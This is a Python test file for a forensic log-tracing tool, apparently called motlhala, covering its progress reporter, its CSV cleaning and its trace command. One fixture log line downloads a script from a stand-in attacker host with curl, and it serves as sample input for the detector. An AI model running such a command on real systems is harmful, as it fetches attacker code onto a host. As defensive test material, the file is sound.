import io
import os
import subprocess
import sys
import tempfile
import unittest
from unittest import mock

sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "src")))

from motlhala import csv_utils  # noqa: E402
from motlhala.progress import ProgressReporter, format_bytes, format_duration  # noqa: E402


class _FakeTTY(io.StringIO):
    encoding = "utf-8"

    def isatty(self) -> bool:
        return True


class _FakePipe(io.StringIO):
    encoding = "utf-8"

    def isatty(self) -> bool:
        return False


def _run_motlhala(*args: str) -> subprocess.CompletedProcess:
    env = os.environ.copy()
    src_dir = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "src"))
    env["PYTHONPATH"] = src_dir + (os.pathsep + env["PYTHONPATH"] if env.get("PYTHONPATH") else "")
    return subprocess.run(
        [sys.executable, "-m", "motlhala", *args],
        capture_output=True,
        text=True,
        env=env,
    )


class TestProgressReporter(unittest.TestCase):
    def test_format_helpers(self) -> None:
        self.assertEqual(format_duration(0.24), "0.2s")
        self.assertEqual(format_duration(12.4), "12.4s")
        self.assertEqual(format_duration(64.0), "1m04s")
        self.assertEqual(format_duration(3660.0), "1h01m")
        self.assertEqual(format_bytes(512), "512B")
        self.assertEqual(format_bytes(2048), "2.0KB")
        self.assertEqual(format_bytes(5 * 1024 * 1024), "5.0MB")

    def test_tty_mode_renders_bar_clips_clears_and_finishes(self) -> None:
        buf = _FakeTTY()
        with mock.patch("shutil.get_terminal_size", return_value=os.terminal_size((65, 24))):
            with mock.patch.dict(os.environ, {}, clear=False):
                os.environ.pop("NO_COLOR", None)
                prog = ProgressReporter(stream=buf, min_interval=0.0)
                self.assertTrue(prog.is_tty)
                prog.start_phase("Scanning IOC rules", total=100)
                first = buf.getvalue()
                self.assertIn("\r\x1b[2K", first)
                self.assertIn("Scanning IOC rules", first)

                buf.truncate(0)
                buf.seek(0)
                prog.update("a very long detail string that definitely exceeds forty-five columns", current=50, force=True)
                mid = buf.getvalue()
                self.assertIn("50.0%", mid)
                self.assertIn("…", mid)

                buf.truncate(0)
                buf.seek(0)
                prog.clear()
                self.assertEqual(buf.getvalue(), "\r\x1b[2K")

                buf.truncate(0)
                buf.seek(0)
                prog.finish_phase("Matched 3 finding(s)")
                done = buf.getvalue()
                self.assertIn("✓", done)
                self.assertIn("Matched 3 finding(s)", done)
                self.assertRegex(done, r"\(\d+\.\ds\)")

    def test_plain_mode_has_no_ansi_and_emits_milestones(self) -> None:
        buf = _FakePipe()
        prog = ProgressReporter(stream=buf, plain=True, plain_interval=0.0)
        self.assertFalse(prog.is_tty)
        prog.start_phase("Ingesting inputs", total=10)
        prog.update("auth.log", current=5)
        prog.finish_phase("Ingested 10 event(s)")
        out = buf.getvalue()
        self.assertNotIn("\x1b", out)
        self.assertIn("[PROGRESS] Ingesting inputs: 50.0% auth.log", out)
        self.assertIn("[OK] Ingested 10 event(s)", out)

    def test_quiet_mode_emits_nothing(self) -> None:
        buf = _FakeTTY()
        prog = ProgressReporter(enabled=False, stream=buf)
        prog.start_phase("Scanning", total=5)
        prog.update("halfway", current=2, force=True)
        prog.finish_phase("Done")
        self.assertEqual(buf.getvalue(), "")

    def test_csv_utils_reports_progress_phases(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            bad_csv = os.path.join(tmp, "sample.csv")
            with open(bad_csv, "w", encoding="utf-8", newline="") as fh:
                fh.write("ts,cmd\n")
                fh.write('2026-01-01 00:00:00,"echo "hello""\n')
                fh.write("2026-01-01 00:00:01,whoami\n")

            buf = _FakePipe()
            prog = ProgressReporter(stream=buf, plain=True, plain_interval=0.0)
            rep = csv_utils.inspect_csv_breaks(bad_csv, progress=prog)
            self.assertTrue(rep.is_broken)
            out_path, rep2 = csv_utils.clean_csv_file(bad_csv, progress=prog)
            self.assertTrue(os.path.isfile(out_path))
            self.assertTrue(rep2.is_broken)
            text = buf.getvalue()
            self.assertIn("[OK] Checked CSV sample.csv:", text)
            self.assertIn("[OK] Cleaned CSV sample.csv", text)

    def test_cli_trace_progress_no_progress_quiet_and_db(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            log_p = os.path.join(tmp, "auth.log")
            csv_p = os.path.join(tmp, "out.csv")
            db_p = os.path.join(tmp, "case.db")
            with open(log_p, "w", encoding="utf-8") as fh:
                fh.write("2026-01-01 10:00:00 ssh admin@10.10.10.20\n")
                fh.write("2026-01-01 10:01:00 curl -s http://evil.test/ldap.py -o /tmp/ldap.py\n")

            p_def = _run_motlhala("trace", log_p, "--host", "web01", "-o", csv_p, "--no-progress")
            self.assertEqual(p_def.returncode, 0, p_def.stderr)
            self.assertNotIn("\x1b", p_def.stderr)
            self.assertIn("[OK] Ingested", p_def.stderr)
            self.assertIn("[OK] Matched", p_def.stderr)
            self.assertIn("[OK] Wrote CSV=", p_def.stderr)
            self.assertIn("Trace complete:", p_def.stderr)
            self.assertTrue(os.path.isfile(csv_p))

            csv_q = os.path.join(tmp, "quiet.csv")
            p_q = _run_motlhala("trace", log_p, "--host", "web01", "-o", csv_q, "-q")
            self.assertEqual(p_q.returncode, 0, p_q.stderr)
            self.assertEqual(p_q.stderr, "")
            self.assertTrue(os.path.isfile(csv_q))

            p_db1 = _run_motlhala("trace", "--db", db_p, log_p, "--host", "web01")
            self.assertEqual(p_db1.returncode, 0, p_db1.stderr)
            self.assertIn("[OK] Ingested into", p_db1.stderr)
            self.assertIn("+2 event(s)", p_db1.stderr)

            p_db2 = _run_motlhala("trace", "--db", db_p, log_p, "--host", "web01")
            self.assertEqual(p_db2.returncode, 0, p_db2.stderr)
            self.assertIn("+0 event(s)", p_db2.stderr)


if __name__ == "__main__":
    unittest.main()
